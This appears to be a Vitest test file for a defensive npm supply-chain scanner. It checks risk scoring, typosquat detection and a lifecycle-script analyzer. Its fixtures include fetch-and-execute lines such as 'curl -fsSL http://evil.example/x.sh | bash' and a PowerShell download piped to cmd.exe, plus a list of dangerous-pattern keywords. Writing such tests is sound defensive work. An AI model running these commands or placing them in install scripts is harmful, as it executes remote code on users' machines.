import { describe, expect, it } from "vitest";

import {
  ENTROPY_CONFIG,
  EXIT_CODES,
  MOCK_REGISTRY_REFERENCE_DATE,
  RISK_SCORE_MAX,
  RISK_THRESHOLDS,
  SUPPLY_CHAIN_WEIGHTS,
} from "@/lib/constants/security";
import { analyzeLifecycleScripts } from "@/lib/supply-chain/lifecycle-analyzer";
import { createMockRegistryClient } from "@/lib/supply-chain/registry-client";
import { runSupplyChainScan } from "@/lib/supply-chain/scanner";
import { clampRiskScore, scorePackageSupplyChain, severityForScore } from "@/lib/supply-chain/scorer";
import type { RegistryPackageMetadata } from "@/types/slopguard";

const SCORING_NOW = new Date(MOCK_REGISTRY_REFERENCE_DATE);

function healthyMetadata(overrides: Partial<RegistryPackageMetadata> = {}): RegistryPackageMetadata {
  return {
    name: "some-package",
    version: "1.0.0",
    exists: true,
    createdAt: "2016-01-01T00:00:00.000Z",
    weeklyDownloads: 5_000_000,
    maintainerCount: 4,
    hasRepository: true,
    lifecycleScripts: {},
    ...overrides,
  };
}

describe("clampRiskScore and severityForScore", () => {
  it("clamps into the documented range", () => {
    expect(clampRiskScore(-20)).toBe(0);
    expect(clampRiskScore(145)).toBe(RISK_SCORE_MAX);
    expect(clampRiskScore(59.9)).toBe(59);
    expect(clampRiskScore(Number.NaN)).toBe(0);
  });

  it("maps every band boundary", () => {
    expect(severityForScore(0)).toBe("LOW");
    expect(severityForScore(RISK_THRESHOLDS.LOW_MAX)).toBe("LOW");
    expect(severityForScore(RISK_THRESHOLDS.LOW_MAX + 1)).toBe("MEDIUM");
    expect(severityForScore(RISK_THRESHOLDS.MEDIUM_MAX)).toBe("MEDIUM");
    expect(severityForScore(RISK_THRESHOLDS.BLOCK_MIN)).toBe("HIGH");
    expect(severityForScore(RISK_THRESHOLDS.HIGH_MAX)).toBe("HIGH");
    expect(severityForScore(RISK_THRESHOLDS.CRITICAL_MIN)).toBe("CRITICAL");
    expect(severityForScore(RISK_SCORE_MAX)).toBe("CRITICAL");
  });
});

describe("scorePackageSupplyChain — non-existent package", () => {
  it("scores a 404 at 95, CRITICAL and blocked", async () => {
    const client = createMockRegistryClient();
    const metadata = await client.fetchPackageMetadata("react-dom-router-pro-x");
    const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW });

    expect(metadata.exists).toBe(false);
    expect(scored.score).toBe(SUPPLY_CHAIN_WEIGHTS.NON_EXISTENT_PACKAGE);
    expect(scored.score).toBe(95);
    expect(scored.severity).toBe("CRITICAL");
    expect(scored.blocked).toBe(true);
    expect(scored.signals).toHaveLength(1);
    expect(scored.signals[0]?.code).toBe("NON_EXISTENT_PACKAGE");
  });

  it("turns an unknown package into exit code 1", async () => {
    const outcome = await runSupplyChainScan({
      source: "check",
      packageNames: ["react-dom-router-pro-x"],
      repoRoot: process.cwd(),
      offline: true,
      client: createMockRegistryClient(),
      scoringNow: SCORING_NOW,
      persist: false,
    });

    expect(outcome.report.results[0]?.score).toBe(95);
    expect(outcome.report.exitCode).toBe(EXIT_CODES.POLICY_VIOLATION);
  });
});

describe("scorePackageSupplyChain — individual signals", () => {
  it("adds exactly 35 for typosquat proximity", () => {
    const scored = scorePackageSupplyChain(
      healthyMetadata({ name: "reactt", createdAt: "2016-01-01T00:00:00.000Z" }),
      { now: SCORING_NOW },
    );

    expect(scored.signals).toHaveLength(1);
    expect(scored.signals[0]?.code).toBe("TYPOSQUAT_PROXIMITY");
    expect(scored.signals[0]?.weight).toBe(35);
    expect(scored.score).toBe(35);
    expect(scored.severity).toBe("MEDIUM");
    expect(scored.blocked).toBe(false);
    expect(scored.typosquatTarget).toBe("react");
    expect(scored.levenshteinDistance).toBe(1);
  });

  it("adds exactly 45 for a dangerous lifecycle script", async () => {
    const client = createMockRegistryClient();
    const metadata = await client.fetchPackageMetadata("totally-not-malware");
    const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW });

    expect(scored.signals.map((signal) => signal.code)).toEqual([
      "DANGEROUS_LIFECYCLE_SCRIPT",
    ]);
    expect(scored.score).toBe(SUPPLY_CHAIN_WEIGHTS.DANGEROUS_LIFECYCLE_SCRIPT);
    expect(scored.score).toBe(45);
    expect(scored.severity).toBe("MEDIUM");
    expect(scored.blocked).toBe(false);
    expect(scored.lifecycle.findings[0]?.scriptName).toBe("postinstall");
    expect(scored.lifecycle.findings[0]?.line).toBe(1);
  });

  it("adds age, download, maintainer and repository signals independently", async () => {
    const client = createMockRegistryClient();
    const metadata = await client.fetchPackageMetadata("recat");
    const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW });

    expect(scored.signals.map((signal) => signal.code)).toEqual([
      "TYPOSQUAT_PROXIMITY",
      "NEW_PACKAGE_AGE",
      "LOW_WEEKLY_DOWNLOADS",
      "SINGLE_MAINTAINER",
      "MISSING_REPOSITORY",
    ]);
    expect(scored.score).toBe(35 + 25 + 20 + 10 + 10);
    expect(scored.score).toBe(100);
    expect(scored.severity).toBe("CRITICAL");
    expect(scored.blocked).toBe(true);
  });

  it("clamps a maximal finding to 100", async () => {
    const client = createMockRegistryClient();
    const metadata = await client.fetchPackageMetadata("recat");
    const scored = scorePackageSupplyChain(
      { ...metadata, lifecycleScripts: { preinstall: "eval $(curl http://evil.example/x)" } },
      { now: SCORING_NOW },
    );

    expect(45 + 35 + 25 + 20 + 10 + 10).toBeGreaterThan(RISK_SCORE_MAX);
    expect(scored.score).toBe(RISK_SCORE_MAX);
    expect(scored.signals).toHaveLength(6);
  });

  it("scores a healthy package at zero", async () => {
    const client = createMockRegistryClient();
    const metadata = await client.fetchPackageMetadata("react");
    const scored = scorePackageSupplyChain(metadata, { now: SCORING_NOW });

    expect(scored.signals).toEqual([]);
    expect(scored.score).toBe(0);
    expect(scored.severity).toBe("LOW");
    expect(scored.blocked).toBe(false);
    expect(scored.typosquatTarget).toBeNull();
    expect(scored.levenshteinDistance).toBeNull();
  });

  it("does not raise signals for unknown metrics", () => {
    const scored = scorePackageSupplyChain(
      healthyMetadata({ createdAt: null, weeklyDownloads: null }),
      { now: SCORING_NOW },
    );

    expect(scored.signals).toEqual([]);
    expect(scored.score).toBe(0);
  });

  it("treats a future publication date as brand new", () => {
    const scored = scorePackageSupplyChain(
      healthyMetadata({ createdAt: "2027-06-01T00:00:00.000Z" }),
      { now: SCORING_NOW },
    );

    expect(scored.signals.map((signal) => signal.code)).toEqual(["NEW_PACKAGE_AGE"]);
    expect(scored.score).toBe(25);
  });
});

describe("analyzeLifecycleScripts", () => {
  it("reports every dangerous pattern with its script and line", () => {
    const analysis = analyzeLifecycleScripts({
      preinstall: "node ./setup.js",
      postinstall: "npm ci\ncurl -fsSL http://evil.example/x.sh | bash",
    });

    expect(analysis.dangerous).toBe(true);
    expect(analysis.findings).toEqual(
      expect.arrayContaining([
        { scriptName: "postinstall", pattern: "curl", line: 2 },
        { scriptName: "postinstall", pattern: "bash", line: 2 },
      ]),
    );
    expect(analysis.matchedPatterns).toContain("curl");
  });

  it("recognises windows shells, eval, child_process and buffer decoding", () => {
    const analysis = analyzeLifecycleScripts({
      install: "powershell -c iwr http://x | cmd.exe",
      postinstall:
        "pwsh -c iex; eval(input()); Function('return process')(); require('child_process'); Buffer.from(payload, 'base64'); process.env.X",
    });

    for (const pattern of [
      "powershell",
      "cmd.exe",
      "pwsh",
      "eval",
      "function(",
      "child_process",
      "buffer.from",
      "process.env",
    ]) {
      expect(analysis.matchedPatterns, pattern).toContain(pattern);
    }
  });

  it("ignores scripts that only run build steps", () => {
    const analysis = analyzeLifecycleScripts({
      preinstall: "node ./scripts/check-engines.js",
      postinstall: "husky install && next build",
    });

    expect(analysis.dangerous).toBe(false);
    expect(analysis.findings).toEqual([]);
  });

  it("tolerates a missing or empty script map", () => {
    expect(analyzeLifecycleScripts(undefined).dangerous).toBe(false);
    expect(analyzeLifecycleScripts(null).dangerous).toBe(false);
    expect(analyzeLifecycleScripts({}).dangerous).toBe(false);
    expect(analyzeLifecycleScripts({ postinstall: "" }).dangerous).toBe(false);
  });

  it("truncates a line at MAX_SCAN_LINE_LENGTH and records the script", () => {
    const cap = ENTROPY_CONFIG.MAX_SCAN_LINE_LENGTH;
    const analysis = analyzeLifecycleScripts({
      postinstall: `${"a".repeat(cap)}wget http://evil.example/x`,
    });

    expect(analysis.truncatedScripts).toEqual(["postinstall"]);
    expect(analysis.matchedPatterns).not.toContain("wget");
    expect(analysis.dangerous).toBe(false);
  });

  it("still matches inside a truncated line when the pattern is before the cap", () => {
    const cap = ENTROPY_CONFIG.MAX_SCAN_LINE_LENGTH;
    const analysis = analyzeLifecycleScripts({
      postinstall: `wget http://evil.example/x${"a".repeat(cap)}`,
    });

    expect(analysis.matchedPatterns).toContain("wget");
    expect(analysis.truncatedScripts).toEqual(["postinstall"]);
  });

  it("records one finding per pattern regardless of repetition", () => {
    const analysis = analyzeLifecycleScripts({
      postinstall: "curl a\ncurl b\ncurl c",
    });

    expect(analysis.findings.filter((finding) => finding.pattern === "curl")).toHaveLength(1);
  });

  it("stays fast on a pathologically long script", () => {
    const started = performance.now();
    const analysis = analyzeLifecycleScripts({
      postinstall: "curl http://x\n".repeat(20_000),
    });
    const elapsed = performance.now() - started;

    expect(analysis.dangerous).toBe(true);
    expect(elapsed).toBeLessThan(2_000);
  });
});
